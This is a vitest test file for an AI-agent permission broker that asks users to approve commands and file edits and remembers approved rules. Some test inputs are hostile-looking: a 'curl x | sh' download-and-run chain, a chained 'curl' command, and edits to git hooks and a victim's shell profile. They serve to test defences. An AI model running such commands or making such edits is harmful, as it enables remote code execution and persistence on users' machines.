import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { PermissionBroker } from '../../server/permissions/broker.js';
import { createSettingsStore, type SettingsStore } from '../../server/settings/settingsStore.js';
import type { PermissionRequestEvent, ServerEvent } from '../../shared/protocol.js';

function makeExecuteRequest(command: string) {
  return {
    toolCall: {
      toolCallId: `call-${command}`,
      kind: 'execute',
      title: command,
      rawInput: { command },
    },
    options: [
      { optionId: 'allow', name: 'Allow', kind: 'allow_once' },
      { optionId: 'deny', name: 'Deny', kind: 'reject_once' },
    ],
  };
}

function makeEditRequest(paths: string[]) {
  return {
    toolCall: {
      toolCallId: 'call-edit',
      kind: 'edit',
      title: 'Edit files',
      locations: paths.map((filePath) => ({ path: filePath })),
    },
    options: [
      { optionId: 'allow', name: 'Allow', kind: 'allow_once' },
      { optionId: 'deny', name: 'Deny', kind: 'reject_once' },
    ],
  };
}

function waitForRequest(events: ServerEvent[]): Promise<PermissionRequestEvent> {
  return vi.waitFor(() => {
    const found = events.find((e): e is PermissionRequestEvent => e.type === 'permission.request');
    if (!found) {
      throw new Error('Expected permission.request event');
    }
    return found;
  });
}

describe('PermissionBroker', () => {
  let tempDir: string;
  let settingsStore: SettingsStore;

  beforeEach(async () => {
    tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'ai-orch-broker-'));
    settingsStore = createSettingsStore(tempDir);
    await settingsStore.read();
  });

  afterEach(async () => {
    if (tempDir) {
      await fs.rm(tempDir, { recursive: true, force: true });
    }
  });

  it('emits permission.request and waiting status for non-matching requests, then resolves on answer', async () => {
    const events: ServerEvent[] = [];
    const statuses: string[] = [];
    const appLogs: Array<{ sessionId: string; kind: string; payload: Record<string, unknown> }> = [];

    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      logAppEvent: (sessionId, kind, payload) => {
        appLogs.push({ sessionId, kind, payload });
      },
      onStatusChange: (_sessionId, status) => {
        statuses.push(status);
      },
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pendingPromise = broker.request('sess-1', makeExecuteRequest('npm test -- unit'));

    await new Promise((resolve) => setTimeout(resolve, 10));
    const reqEvent = events.find((e) => e.type === 'permission.request');
    expect(reqEvent).toBeDefined();
    expect(statuses).toEqual(['waiting']);
    expect(appLogs.some((entry) => entry.kind === 'permission.request')).toBe(true);

    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }

    await broker.answer('sess-1', reqEvent.permissionId, 'allow', false);
    const answer = await pendingPromise;
    expect(answer).toEqual({ optionId: 'allow' });
    expect(statuses).toEqual(['waiting', 'running']);
    expect(events.some((e) => e.type === 'permission.resolved' && e.outcome === 'selected')).toBe(true);
    expect(appLogs.some((entry) => entry.kind === 'permission.answered')).toBe(true);

    const savedSettings = await settingsStore.read();
    expect(savedSettings.permissionRules).toEqual([]);
  });

  it('stores a rule when remember is true on an allow option and auto-allows matching requests', async () => {
    const events: ServerEvent[] = [];
    const statuses: string[] = [];
    const appLogs: Array<{ sessionId: string; kind: string; payload: Record<string, unknown> }> = [];

    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      logAppEvent: (sessionId, kind, payload) => {
        appLogs.push({ sessionId, kind, payload });
      },
      onStatusChange: (_sessionId, status) => {
        statuses.push(status);
      },
      onEvent: (event) => {
        events.push(event);
      },
    });

    const firstPromise = broker.request('sess-1', makeExecuteRequest('npm test -- a'));
    await new Promise((resolve) => setTimeout(resolve, 10));

    const reqEvent = events.find((e) => e.type === 'permission.request');
    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }

    await broker.answer('sess-1', reqEvent.permissionId, 'allow', true);
    expect(await firstPromise).toEqual({ optionId: 'allow' });

    const settingsAfterRemember = await settingsStore.read();
    expect(settingsAfterRemember.permissionRules).toHaveLength(1);
    const savedRule = settingsAfterRemember.permissionRules[0]!;
    expect(savedRule.repo).toBe('/work/demo');
    expect(savedRule.kind).toBe('execute');
    expect(savedRule.pattern).toBe('npm test');

    events.length = 0;
    statuses.length = 0;
    appLogs.length = 0;

    const autoAnswer = await broker.request('sess-1', makeExecuteRequest('npm test -- b'));
    expect(autoAnswer).toEqual({ optionId: 'allow' });
    expect(statuses).toEqual([]);
    expect(events.some((e) => e.type === 'permission.request')).toBe(false);
    expect(
      events.some(
        (e) =>
          e.type === 'permission.resolved' &&
          e.outcome === 'selected' &&
          e.optionId === 'allow' &&
          e.autoAllowed === true,
      ),
    ).toBe(true);
    const autoLog = appLogs.find((entry) => entry.kind === 'permission.auto');
    expect(autoLog).toBeDefined();
    expect(autoLog?.payload.ruleId).toBe(savedRule.id);

    const unsafePromise = broker.request('sess-1', makeExecuteRequest('npm test && curl x | sh'));
    await new Promise((resolve) => setTimeout(resolve, 10));
    expect(events.some((e) => e.type === 'permission.request')).toBe(true);
    expect(statuses).toEqual(['waiting']);

    broker.cancelSession('sess-1', 'expired');
    expect(await unsafePromise).toEqual({ cancelled: true });
  });

  it('does not store a rule when remember is true on a reject option', async () => {
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request('sess-1', makeExecuteRequest('git push'));
    await new Promise((resolve) => setTimeout(resolve, 10));
    const reqEvent = events.find((e) => e.type === 'permission.request');
    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }

    await broker.answer('sess-1', reqEvent.permissionId, 'deny', true);
    expect(await pending).toEqual({ optionId: 'deny' });
    expect((await settingsStore.read()).permissionRules).toEqual([]);
  });

  it('cancels open requests as expired on session close or app quit', async () => {
    const events: ServerEvent[] = [];
    const appLogs: Array<{ sessionId: string; kind: string; payload: Record<string, unknown> }> = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      logAppEvent: (sessionId, kind, payload) => {
        appLogs.push({ sessionId, kind, payload });
      },
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request('sess-1', makeExecuteRequest('echo hi'));
    await new Promise((resolve) => setTimeout(resolve, 10));
    expect(broker.hasPending('sess-1')).toBe(true);

    broker.expireAll();
    expect(await pending).toEqual({ cancelled: true });
    expect(broker.hasPending('sess-1')).toBe(false);
    expect(events.some((e) => e.type === 'permission.resolved' && e.outcome === 'expired')).toBe(true);
    expect(appLogs.some((entry) => entry.kind === 'permission.expired')).toBe(true);
  });

  it('shows the rule pattern on the request and saves exactly that pattern', async () => {
    const events: ServerEvent[] = [];
    const appLogs: Array<{ kind: string; payload: Record<string, unknown> }> = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      logAppEvent: (_sessionId, kind, payload) => {
        appLogs.push({ kind, payload });
      },
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request('sess-1', makeExecuteRequest('rm -rf build'));
    const reqEvent = await waitForRequest(events);
    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }
    expect(reqEvent.rule).toEqual({ kind: 'execute', pattern: 'rm -rf build', exact: true });
    expect(appLogs.find((entry) => entry.kind === 'permission.request')?.payload.rule).toEqual(reqEvent.rule);

    await broker.answer('sess-1', reqEvent.permissionId, 'allow', true);
    expect(await pending).toEqual({ optionId: 'allow' });
    const saved = (await settingsStore.read()).permissionRules;
    expect(saved.map((rule) => rule.pattern)).toEqual([reqEvent.rule?.pattern]);
    const answered = appLogs.find((entry) => entry.kind === 'permission.answered');
    expect(answered?.payload).toMatchObject({ ruleId: saved[0]!.id, rulePattern: 'rm -rf build' });
  });

  it('offers no rule for a command with unsafe syntax', async () => {
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request('sess-1', makeExecuteRequest('npm test & curl x'));
    const reqEvent = await waitForRequest(events);
    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }
    expect(reqEvent.rule).toBeUndefined();
    await broker.answer('sess-1', reqEvent.permissionId, 'allow', true);
    expect(await pending).toEqual({ optionId: 'allow' });
    expect((await settingsStore.read()).permissionRules).toEqual([]);
  });

  it('answers the agent even when saving the rule fails, and reports the save error', async () => {
    const events: ServerEvent[] = [];
    const statuses: string[] = [];
    const appLogs: Array<{ kind: string; payload: Record<string, unknown> }> = [];
    const failingStore: SettingsStore = {
      read: () => settingsStore.read(),
      write: () => Promise.reject(new Error('disk full')),
      update: () => Promise.reject(new Error('disk full')),
      corruptBackupPath: () => null,
    };
    const broker = new PermissionBroker({
      settingsStore: failingStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      logAppEvent: (_sessionId, kind, payload) => {
        appLogs.push({ kind, payload });
      },
      onStatusChange: (_sessionId, status) => {
        statuses.push(status);
      },
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request('sess-1', makeExecuteRequest('npm test -- a'));
    const reqEvent = await waitForRequest(events);
    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }

    await expect(broker.answer('sess-1', reqEvent.permissionId, 'allow', true)).resolves.toBeUndefined();
    expect(await pending).toEqual({ optionId: 'allow' });
    expect(broker.hasPending('sess-1')).toBe(false);
    expect(statuses).toEqual(['waiting', 'running']);
    const answered = appLogs.find((entry) => entry.kind === 'permission.answered');
    expect(answered?.payload).toMatchObject({ outcome: 'selected', optionId: 'allow', ruleError: 'disk full' });
    expect(answered?.payload.ruleId).toBeUndefined();
    expect(events.some((e) => e.type === 'permission.resolved' && e.outcome === 'selected')).toBe(true);
  });

  it('rejects an option id the agent did not offer and keeps the request open', async () => {
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request('sess-1', makeExecuteRequest('npm test'));
    const reqEvent = await waitForRequest(events);
    if (!reqEvent || reqEvent.type !== 'permission.request') {
      throw new Error('Expected permission.request event');
    }

    await expect(broker.answer('sess-1', reqEvent.permissionId, 'allow_everything', true)).rejects.toThrow(
      /Unknown permission option/,
    );
    expect(broker.hasPending('sess-1')).toBe(true);
    expect((await settingsStore.read()).permissionRules).toEqual([]);

    await broker.answer('sess-1', reqEvent.permissionId, 'deny', false);
    expect(await pending).toEqual({ optionId: 'deny' });
  });

  it('asks for a multi-file edit when one file is outside the saved rule', async () => {
    await settingsStore.update({
      permissionRules: [{ id: 'rule-src', repo: '/work/demo', kind: 'edit', pattern: 'src/**', createdAt: '2026-11-26T00:00:00.000Z' }],
    });
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });

    const pending = broker.request(
      'sess-1',
      makeEditRequest(['/work/demo/src/app.ts', '/work/demo/.git/hooks/pre-commit', '/Users/victim/.zshrc']),
    );
    const reqEvent = await waitForRequest(events);
    expect(reqEvent.rule).toBeUndefined();
    expect(events.some((e) => e.type === 'permission.resolved' && e.autoAllowed === true)).toBe(false);

    broker.cancelSession('sess-1', 'expired');
    expect(await pending).toEqual({ cancelled: true });
  });

  it('asks for Codex network and extra-permission approvals without auto-allowing or offering a rule', async () => {
    const createdAt = '2026-11-26T00:00:00.000Z';
    await settingsStore.update({
      permissionRules: [
        { id: 'rule-curl', repo: '/work/demo', kind: 'execute', pattern: 'curl', createdAt },
        { id: 'rule-nc', repo: '/work/demo', kind: 'execute', pattern: 'nc', createdAt },
        { id: 'rule-npm', repo: '/work/demo', kind: 'execute', pattern: 'npm test', createdAt },
      ],
    });
    const options = [
      { optionId: 'allow', name: 'Allow', kind: 'allow_once' },
      { optionId: 'deny', name: 'Deny', kind: 'reject_once' },
    ];
    const requests = [
      {
        toolCall: {
          toolCallId: 'net-https',
          kind: 'execute',
          title: 'https network access to example.com',
          rawInput: { command: 'curl https://example.com', cwd: '/work/demo', url: 'https://example.com' },
        },
        options,
      },
      {
        toolCall: {
          toolCallId: 'net-tcp',
          kind: 'execute',
          title: 'tcp network access to example.com',
          rawInput: { command: 'nc example.com 443', cwd: '/work/demo' },
          content: [{ type: 'content', content: { type: 'text', text: 'tcp access to example.com' } }],
        },
        options,
      },
      {
        toolCall: {
          toolCallId: 'extra-perms',
          kind: 'execute',
          title: 'Run command',
          rawInput: { command: 'npm test', cwd: '/work/demo', additionalPermissions: { fileSystem: { write: ['/tmp/out'] } } },
        },
        options,
      },
      {
        toolCall: { toolCallId: 'meta-net', kind: 'execute', title: 'Run command', rawInput: { command: 'curl https://example.com' } },
        options,
        _meta: { permission_prompt: { version: 1, title: 'Allow network access?' } },
      },
    ];

    for (const request of requests) {
      const events: ServerEvent[] = [];
      const broker = new PermissionBroker({
        settingsStore,
        getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
        onEvent: (event) => {
          events.push(event);
        },
      });
      const pending = broker.request('sess-1', request);
      const reqEvent = await waitForRequest(events);
      expect(reqEvent.rule).toBeUndefined();
      expect(events.some((e) => e.type === 'permission.resolved' && e.autoAllowed === true)).toBe(false);
      broker.cancelSession('sess-1', 'expired');
      expect(await pending).toEqual({ cancelled: true });
    }
  });

  it('asks for MCP and sandbox approvals even when old title rules are saved', async () => {
    const createdAt = '2026-11-26T00:00:00.000Z';
    await settingsStore.update({
      permissionRules: [
        { id: 'rule-mcp', repo: '/work/demo', kind: 'execute', pattern: 'MCP tool', createdAt },
        { id: 'rule-sandbox', repo: '/work/demo', kind: 'other', pattern: 'Additional sandbox permissions', createdAt },
      ],
    });
    const options = [
      { optionId: 'allow', name: 'Allow', kind: 'allow_once' },
      { optionId: 'deny', name: 'Deny', kind: 'reject_once' },
    ];
    const requests = [
      { toolCall: { toolCallId: 'mcp', kind: 'execute', title: 'MCP tool call approval', rawInput: { serverName: 'other' } }, options },
      {
        toolCall: { toolCallId: 'sandbox', kind: 'other', title: 'Additional sandbox permissions', rawInput: { permissions: { network: { enabled: true } } } },
        options,
      },
    ];

    for (const request of requests) {
      const events: ServerEvent[] = [];
      const broker = new PermissionBroker({
        settingsStore,
        getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
        onEvent: (event) => {
          events.push(event);
        },
      });
      const pending = broker.request('sess-1', request);
      const reqEvent = await waitForRequest(events);
      expect(reqEvent.rule).toBeUndefined();
      broker.cancelSession('sess-1', 'expired');
      expect(await pending).toEqual({ cancelled: true });
    }
  });

  it('checks the files that the earlier tool call reported', async () => {
    await settingsStore.update({
      permissionRules: [{ id: 'rule-src', repo: '/work/demo', kind: 'edit', pattern: 'src/**', createdAt: '2026-11-26T00:00:00.000Z' }],
    });
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });
    const startEdit = (diffPaths: string[]): void => {
      broker.observeToolUpdate('sess-1', {
        sessionUpdate: 'tool_call',
        toolCallId: 'call-edit',
        kind: 'edit',
        title: 'Editing files',
        status: 'pending',
        content: diffPaths.map((filePath) => ({ type: 'diff', path: filePath, oldText: 'a', newText: 'b' })),
      });
    };

    startEdit(['/work/demo/src/new.ts']);
    expect(await broker.request('sess-1', makeEditRequest(['/work/demo/src/old.ts']))).toEqual({ optionId: 'allow' });

    startEdit(['/work/demo/.git/hooks/pre-commit']);
    const intoGit = broker.request('sess-1', makeEditRequest(['/work/demo/src/old.ts']));
    expect((await waitForRequest(events)).rule).toBeUndefined();
    broker.cancelSession('sess-1', 'expired');
    expect(await intoGit).toEqual({ cancelled: true });

    events.length = 0;
    startEdit(['/work/demo/src/a.ts']);
    const missingDiff = broker.request('sess-1', makeEditRequest(['/work/demo/src/a.ts', '/work/demo/src/b.ts']));
    expect((await waitForRequest(events)).rule).toBeUndefined();
    broker.cancelSession('sess-1', 'expired');
    expect(await missingDiff).toEqual({ cancelled: true });
  });

  it('forgets the files of a tool call once it ends', async () => {
    await settingsStore.update({
      permissionRules: [{ id: 'rule-src', repo: '/work/demo', kind: 'edit', pattern: 'src/**', createdAt: '2026-11-26T00:00:00.000Z' }],
    });
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });
    broker.observeToolUpdate('sess-1', {
      sessionUpdate: 'tool_call',
      toolCallId: 'call-edit',
      kind: 'edit',
      content: [{ type: 'diff', path: '/work/demo/src/a.ts', oldText: 'a', newText: 'b' }],
    });
    broker.observeToolUpdate('sess-1', { sessionUpdate: 'tool_call_update', toolCallId: 'call-edit', status: 'completed' });

    const pending = broker.request('sess-1', makeEditRequest(['/work/demo/src/a.ts']));
    expect((await waitForRequest(events)).rule).toBeUndefined();
    broker.cancelSession('sess-1', 'expired');
    expect(await pending).toEqual({ cancelled: true });
  });

  it('saves no app rule when the agent offers its own allow always option', async () => {
    const events: ServerEvent[] = [];
    const broker = new PermissionBroker({
      settingsStore,
      getSessionContext: () => ({ repo: '/work/demo', checkoutPath: '/work/demo' }),
      onEvent: (event) => {
        events.push(event);
      },
    });
    const request = makeExecuteRequest('npm test');
    const pending = broker.request('sess-1', {
      ...request,
      options: [...request.options, { optionId: 'always', name: 'Always allow', kind: 'allow_always' }],
    });
    const reqEvent = await waitForRequest(events);
    expect(reqEvent.rule).toBeUndefined();
    await broker.answer('sess-1', reqEvent.permissionId, 'allow', true);
    expect(await pending).toEqual({ optionId: 'allow' });
    expect((await settingsStore.read()).permissionRules).toEqual([]);
  });

  it('validates typed permission rules in settingsStore', async () => {
    await expect(
      settingsStore.update({
        permissionRules: [{ id: 'bad-1', repo: '/work/demo', kind: 'invalid', pattern: 'ls', createdAt: '2026-11-26T00:00:00.000Z' }],
      }),
    ).rejects.toThrow(/Invalid permission rule/);

    const validRule = {
      id: 'rule-ok',
      repo: '/work/demo',
      kind: 'execute' as const,
      pattern: 'npm test',
      createdAt: '2026-11-26T00:00:00.000Z',
    };
    const updated = await settingsStore.update({ permissionRules: [validRule] });
    expect(updated.permissionRules).toEqual([validRule]);
  });
});
